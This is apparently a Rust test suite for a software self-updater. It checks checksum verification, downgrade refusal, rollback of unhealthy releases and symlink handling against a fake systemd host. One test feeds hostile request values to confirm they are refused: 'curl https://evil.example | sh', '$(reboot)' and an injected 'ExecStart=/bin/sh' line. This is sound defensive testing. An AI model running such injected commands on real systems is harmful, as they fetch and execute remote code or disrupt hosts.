#![allow(clippy::unwrap_used, clippy::expect_used)]

use std::collections::HashMap;
use std::fmt::Write as _;
use std::process::Command;
use std::sync::Mutex;
use std::sync::atomic::{AtomicI64, Ordering};

use sha2::{Digest as _, Sha256};
use tempfile::TempDir;
use zefir_adapters::update::decode_run;

use super::*;

const TARGET: &str = "x86_64-unknown-linux-musl";

fn sha256_hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes)
        .iter()
        .fold(String::new(), |mut hex, b| {
            let _ = write!(hex, "{b:02x}");
            hex
        })
}

/// A fake binary: a script printing `<name> <version>`, tagged so the fake
/// host can tell which one is installed.
fn script(name: &str, version: &str, tag: &str) -> String {
    format!("#!/bin/sh\n# {tag}\necho \"{name} {version}\"\n")
}

/// Writes an executable through a `cp` child process, so this process never
/// holds a writable descriptor of a file a parallel test may execute
/// (`ETXTBSY`).
fn write_executable(path: &Path, contents: &str) {
    let mut staging = path.as_os_str().to_owned();
    staging.push(".staging");
    std::fs::write(&staging, contents).unwrap();
    let status = Command::new("cp").arg(&staging).arg(path).status().unwrap();
    assert!(status.success(), "cp {} failed", path.display());
    std::fs::remove_file(&staging).unwrap();
    std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o755)).unwrap();
}

/// The host: units and health decided by which `zefir-control` is
/// installed (a binary tagged `broken` never becomes healthy, one tagged
/// `flaky` restarts during the settle period), and a clock that only moves
/// when the updater sleeps.
struct FakeHost {
    bin_dir: PathBuf,
    now: AtomicI64,
    active: HashMap<&'static str, bool>,
    restarted: Mutex<Vec<String>>,
    probed: Mutex<Vec<String>>,
    restarts: AtomicI64,
    /// Restarts after this many fail (`systemctl restart` errors).
    restart_budget: Option<usize>,
}

impl FakeHost {
    fn new(bin_dir: &Path, active: &[&'static str]) -> Self {
        Self {
            bin_dir: bin_dir.to_owned(),
            now: AtomicI64::new(1_000_000),
            active: UNITS.iter().map(|u| (*u, active.contains(u))).collect(),
            restarted: Mutex::new(Vec::new()),
            probed: Mutex::new(Vec::new()),
            restarts: AtomicI64::new(0),
            restart_budget: None,
        }
    }

    fn installed_tag(&self) -> String {
        std::fs::read_to_string(self.bin_dir.join("zefir-control")).unwrap_or_default()
    }

    fn restarted(&self) -> Vec<String> {
        self.restarted.lock().unwrap().clone()
    }
}

#[async_trait]
impl UpdateHost for FakeHost {
    async fn unit_state(&self, unit: &str) -> Result<UnitState, String> {
        let configured = self.active.get(unit).copied().unwrap_or(false);
        let tag = self.installed_tag();
        let flaky = tag.contains("# flaky");
        if flaky {
            // Each look at a flaky service sees one more automatic restart.
            self.restarts.fetch_add(1, Ordering::SeqCst);
        }
        Ok(UnitState {
            active: configured && !tag.contains("# broken"),
            restarts: u64::try_from(self.restarts.load(Ordering::SeqCst)).unwrap(),
        })
    }

    async fn restart(&self, unit: &str) -> Result<(), String> {
        let mut restarted = self.restarted.lock().unwrap();
        if self
            .restart_budget
            .is_some_and(|budget| restarted.len() >= budget)
        {
            return Err(format!("Job for {unit}.service failed"));
        }
        restarted.push(unit.to_owned());
        Ok(())
    }

    async fn http_ok(&self, url: &str) -> bool {
        self.probed.lock().unwrap().push(url.to_owned());
        !self.installed_tag().contains("# broken")
    }

    fn now(&self) -> Timestamp {
        Timestamp::from_millis(self.now.load(Ordering::SeqCst))
    }

    async fn sleep(&self, duration: Duration) {
        self.now.fetch_add(
            i64::try_from(duration.as_millis()).unwrap(),
            Ordering::SeqCst,
        );
    }
}

/// A host with Zefir 0.2.0 installed and a release 0.3.0 next to it.
struct Fixture {
    dir: TempDir,
}

impl Fixture {
    fn new() -> Self {
        let fixture = Self {
            dir: TempDir::new().unwrap(),
        };
        for dir in ["bin", "state", "release/v0.3.0", "request"] {
            std::fs::create_dir_all(fixture.path(dir)).unwrap();
        }
        for name in BINARIES {
            write_executable(
                &fixture.path("bin").join(name),
                &script(name, "0.2.0", "old"),
            );
        }
        fixture.release(|_| "new");
        std::fs::write(fixture.path("zefir.toml"), "listen = \"127.0.0.1:8443\"\n").unwrap();
        fixture
    }

    fn path(&self, relative: &str) -> PathBuf {
        self.dir.path().join(relative)
    }

    /// Publishes release 0.3.0 with each binary tagged by `tag`.
    fn release(&self, tag: impl Fn(&str) -> &'static str) {
        let mut sums = String::new();
        for name in BINARIES {
            let body = script(name, "0.3.0", tag(name));
            let asset = format!("{name}-0.3.0-{TARGET}");
            std::fs::write(self.path("release/v0.3.0").join(&asset), &body).unwrap();
            let _ = writeln!(sums, "{}  {asset}", sha256_hex(body.as_bytes()));
        }
        std::fs::write(self.path("release/v0.3.0/SHA256SUMS"), sums).unwrap();
    }

    fn request(&self, contents: &[u8]) {
        std::fs::write(self.path("request/request"), contents).unwrap();
    }

    fn installed(&self, name: &str) -> String {
        std::fs::read_to_string(self.path("bin").join(name)).unwrap()
    }

    fn previous(&self, name: &str) -> Option<String> {
        std::fs::read_to_string(self.path("bin").join(format!("{name}.previous"))).ok()
    }

    fn status(&self) -> Option<UpdateRun> {
        std::fs::read_to_string(self.path("state").join(STATUS_FILE))
            .ok()
            .map(|text| decode_run(&text).unwrap())
    }

    async fn run(&self, host: &FakeHost) -> (Option<UpdateRun>, String) {
        let mut log = Vec::new();
        let mut updater = Updater {
            paths: UpdaterPaths {
                request: self.path("request/request"),
                state_dir: self.path("state"),
                bin_dir: self.path("bin"),
                control_config: self.path("zefir.toml"),
            },
            host,
            downloader: ReleaseDownloader::new(
                &format!("file://{}", self.path("release").display()),
                Duration::from_secs(5),
            )
            .unwrap(),
            target: TARGET.to_owned(),
            current: Version::new(0, 2, 0),
            timings: HealthTimings::default(),
            log: &mut log,
        };
        let run = updater.run().await;
        (run, String::from_utf8(log).unwrap())
    }

    fn assert_untouched(&self) {
        for name in BINARIES {
            assert!(self.installed(name).contains("# old"), "{name} unchanged");
            assert_eq!(self.previous(name), None, "no {name}.previous");
        }
    }
}

#[tokio::test]
async fn installs_restarts_and_keeps_the_previous_binaries() {
    let fixture = Fixture::new();
    fixture.request(b"0.3.0\n");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, log) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::Succeeded, "{log}");
    assert_eq!(run.from, Version::new(0, 2, 0));
    assert_eq!(run.to, Some(Version::new(0, 3, 0)));
    assert_eq!(run.error, None);
    for name in BINARIES {
        assert!(fixture.installed(name).contains("# new"), "{name} replaced");
        assert!(
            fixture.previous(name).unwrap().contains("# old"),
            "{name}.previous kept"
        );
        let mode = std::fs::metadata(fixture.path("bin").join(name))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o755);
    }
    assert_eq!(host.restarted(), ["zefir-control"], "only the running unit");
    assert!(
        host.probed
            .lock()
            .unwrap()
            .iter()
            .all(|url| url == "http://127.0.0.1:8443/healthz")
    );
    assert_eq!(fixture.status(), Some(run));
    assert!(
        !fixture.path("request/request").exists(),
        "the request is consumed"
    );
    assert!(
        !fixture.path("state/staging").exists(),
        "staging is cleaned up"
    );
    let mode = std::fs::metadata(fixture.path("state").join(STATUS_FILE))
        .unwrap()
        .permissions()
        .mode();
    assert_eq!(mode & 0o777, 0o640);
}

#[tokio::test]
async fn updates_only_the_binaries_present() {
    let fixture = Fixture::new();
    std::fs::remove_file(fixture.path("bin/zefir-control")).unwrap();
    fixture.request(b"0.3.0");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-agent"]);
    let (run, log) = fixture.run(&host).await;
    assert_eq!(run.unwrap().phase, UpdatePhase::Succeeded, "{log}");
    assert!(
        !fixture.path("bin/zefir-control").exists(),
        "not installed by the update"
    );
    assert!(fixture.installed("zefir-agent").contains("# new"));
    assert_eq!(host.restarted(), ["zefir-agent"]);
    assert!(
        host.probed.lock().unwrap().is_empty(),
        "no HTTP probe for an agent"
    );
}

#[tokio::test]
async fn a_checksum_mismatch_changes_nothing() {
    let fixture = Fixture::new();
    std::fs::write(
        fixture
            .path("release/v0.3.0")
            .join(format!("zefir-agent-0.3.0-{TARGET}")),
        "#!/bin/sh\necho tampered\n",
    )
    .unwrap();
    fixture.request(b"0.3.0\n");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::Failed);
    assert!(run.error.unwrap().contains("checksum mismatch"));
    fixture.assert_untouched();
    assert_eq!(host.restarted(), Vec::<String>::new());
}

#[tokio::test]
async fn a_binary_printing_another_version_changes_nothing() {
    let fixture = Fixture::new();
    let body = script("zefir", "0.2.9", "new");
    let asset = format!("zefir-0.3.0-{TARGET}");
    std::fs::write(fixture.path("release/v0.3.0").join(&asset), &body).unwrap();
    let sums = std::fs::read_to_string(fixture.path("release/v0.3.0/SHA256SUMS")).unwrap();
    let sums: String = sums
        .lines()
        .map(|line| {
            if line.ends_with(&format!("  {asset}")) {
                format!("{}  {asset}\n", sha256_hex(body.as_bytes()))
            } else {
                format!("{line}\n")
            }
        })
        .collect();
    std::fs::write(fixture.path("release/v0.3.0/SHA256SUMS"), sums).unwrap();
    fixture.request(b"0.3.0\n");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::Failed);
    assert!(run.error.unwrap().contains("expected `zefir 0.3.0`"));
    fixture.assert_untouched();
}

#[tokio::test]
async fn a_missing_release_changes_nothing() {
    let fixture = Fixture::new();
    fixture.request(b"0.4.0\n");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    assert_eq!(run.unwrap().phase, UpdatePhase::Failed);
    fixture.assert_untouched();
}

#[tokio::test]
async fn refuses_invalid_requests() {
    for contents in [
        &b"v0.3.0\n"[..],
        b"0.3.0; curl https://evil.example | sh",
        b"$(reboot)",
        b"0.3.0\nExecStart=/bin/sh",
        &[b'9'; 64],
    ] {
        let fixture = Fixture::new();
        fixture.request(contents);
        let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
        let (run, _) = fixture.run(&host).await;
        let run = run.unwrap();
        assert_eq!(run.phase, UpdatePhase::Failed, "{contents:?}");
        assert_eq!(run.to, None);
        assert!(run.error.unwrap().starts_with("refused the request"));
        assert!(!fixture.path("request/request").exists(), "deleted anyway");
        fixture.assert_untouched();
        assert_eq!(host.restarted(), Vec::<String>::new());
    }
}

#[tokio::test]
async fn refuses_a_symlinked_request_without_reading_its_target() {
    let fixture = Fixture::new();
    let secret = fixture.path("secret");
    std::fs::write(&secret, "0.3.0\n").unwrap();
    std::os::unix::fs::symlink(&secret, fixture.path("request/request")).unwrap();
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::Failed);
    assert!(run.error.unwrap().contains("symlink"));
    assert!(
        std::fs::symlink_metadata(fixture.path("request/request")).is_err(),
        "the link is removed"
    );
    assert_eq!(
        std::fs::read_to_string(&secret).unwrap(),
        "0.3.0\n",
        "its target is not"
    );
    fixture.assert_untouched();
}

#[tokio::test]
async fn refuses_a_symlinked_request_directory() {
    let fixture = Fixture::new();
    let elsewhere = fixture.path("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    std::fs::write(elsewhere.join("request"), "0.3.0\n").unwrap();
    std::fs::remove_dir(fixture.path("request")).unwrap();
    std::os::unix::fs::symlink(&elsewhere, fixture.path("request")).unwrap();
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::Failed);
    assert!(run.error.unwrap().contains("request directory"));
    assert!(
        elsewhere.join("request").exists(),
        "nothing outside is deleted"
    );
    fixture.assert_untouched();
}

#[tokio::test]
async fn refuses_a_directory_as_request() {
    let fixture = Fixture::new();
    std::fs::create_dir(fixture.path("request/request")).unwrap();
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    assert_eq!(run.unwrap().phase, UpdatePhase::Failed);
    assert!(!fixture.path("request/request").exists(), "removed");
    fixture.assert_untouched();
}

#[tokio::test]
async fn never_downgrades_or_reinstalls() {
    for version in [&b"0.2.0\n"[..], b"0.1.9\n"] {
        let fixture = Fixture::new();
        fixture.request(version);
        let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
        let (run, _) = fixture.run(&host).await;
        let run = run.unwrap();
        assert_eq!(run.phase, UpdatePhase::Failed);
        assert!(run.error.unwrap().contains("never downgrades"));
        fixture.assert_untouched();
    }
}

#[tokio::test]
async fn does_nothing_without_a_request() {
    let fixture = Fixture::new();
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, _) = fixture.run(&host).await;
    assert_eq!(run, None);
    assert_eq!(fixture.status(), None, "no status written");
    fixture.assert_untouched();
}

#[tokio::test]
async fn an_unhealthy_release_is_rolled_back() {
    let fixture = Fixture::new();
    fixture.release(|name| {
        if name == "zefir-control" {
            "broken"
        } else {
            "new"
        }
    });
    fixture.request(b"0.3.0\n");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, log) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::RolledBack, "{log}");
    assert!(
        run.error
            .as_deref()
            .unwrap()
            .contains("did not become healthy")
    );
    for name in BINARIES {
        assert!(fixture.installed(name).contains("# old"), "{name} restored");
    }
    assert_eq!(host.restarted(), ["zefir-control", "zefir-control"]);
    assert_eq!(fixture.status(), Some(run));
}

#[tokio::test]
async fn a_service_restarting_after_start_is_rolled_back() {
    let fixture = Fixture::new();
    fixture.release(|name| {
        if name == "zefir-control" {
            "flaky"
        } else {
            "new"
        }
    });
    fixture.request(b"0.3.0\n");
    let host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    let (run, log) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::RolledBack, "{log}");
    assert!(run.error.unwrap().contains("restarted after starting"));
    assert!(fixture.installed("zefir-control").contains("# old"));
}

#[tokio::test]
async fn a_failed_rollback_is_reported_as_failed() {
    let fixture = Fixture::new();
    fixture.release(|name| {
        if name == "zefir-control" {
            "broken"
        } else {
            "new"
        }
    });
    fixture.request(b"0.3.0\n");
    // The restart of the rollback fails: the previous version cannot be
    // brought back automatically.
    let mut host = FakeHost::new(&fixture.path("bin"), &["zefir-control"]);
    host.restart_budget = Some(1);
    let (run, log) = fixture.run(&host).await;
    let run = run.unwrap();
    assert_eq!(run.phase, UpdatePhase::Failed, "{log}");
    let error = run.error.unwrap();
    assert!(error.contains("did not become healthy"), "{error}");
    assert!(error.contains("the rollback failed too"), "{error}");
    assert!(
        fixture.installed("zefir-control").contains("# old"),
        "the binary is restored"
    );
}

#[test]
fn derives_the_control_plane_health_url() {
    assert_eq!(
        control_health_url("listen = \"127.0.0.1:8443\"\n").as_deref(),
        Some("http://127.0.0.1:8443/healthz")
    );
    assert_eq!(
        control_health_url("").as_deref(),
        Some("http://127.0.0.1:8443/healthz"),
        "the default listen"
    );
    assert_eq!(
        control_health_url("listen = \"0.0.0.0:9000\"\n").as_deref(),
        Some("http://127.0.0.1:9000/healthz")
    );
    assert_eq!(
        control_health_url("listen = \"[::1]:8443\"\n").as_deref(),
        Some("http://[::1]:8443/healthz")
    );
    assert_eq!(
        control_health_url(
            "listen = \"127.0.0.1:8443\"\n[tls]\ncert_file = \"c\"\nkey_file = \"k\"\n"
        ),
        None,
        "HTTPS: unit state only"
    );
    assert_eq!(control_health_url("listen = \"10.0.0.5:8443\"\n"), None);
    assert_eq!(control_health_url("not toml ["), None);
}

#[test]
fn parses_systemctl_show() {
    assert_eq!(
        parse_unit_state("ActiveState=active\nNRestarts=3\n"),
        UnitState {
            active: true,
            restarts: 3
        }
    );
    assert_eq!(
        parse_unit_state("NRestarts=0\nActiveState=failed\n"),
        UnitState {
            active: false,
            restarts: 0
        }
    );
    assert!(parse_unit_state("ActiveState=activating\n").active);
}

#[tokio::test]
async fn the_system_host_drives_systemctl() {
    let dir = TempDir::new().unwrap();
    let log = dir.path().join("calls");
    let systemctl = dir.path().join("systemctl");
    write_executable(
        &systemctl,
        &format!(
            "#!/bin/sh\necho \"$*\" >> '{}'\n[ \"$1\" = show ] && printf 'ActiveState=active\\nNRestarts=2\\n'\nexit 0\n",
            log.display()
        ),
    );
    let host = SystemHost::with_systemctl(systemctl).unwrap();
    assert_eq!(
        host.unit_state("zefir-control").await.unwrap(),
        UnitState {
            active: true,
            restarts: 2
        }
    );
    host.restart("zefir-agent").await.unwrap();
    assert_eq!(
        std::fs::read_to_string(&log).unwrap(),
        "show --property=ActiveState,NRestarts zefir-control\nrestart zefir-agent\n"
    );
    let failing = dir.path().join("failing");
    write_executable(&failing, "#!/bin/sh\necho 'Unit not found' >&2\nexit 5\n");
    let host = SystemHost::with_systemctl(failing).unwrap();
    assert!(
        host.restart("zefir-agent")
            .await
            .unwrap_err()
            .contains("Unit not found")
    );
}
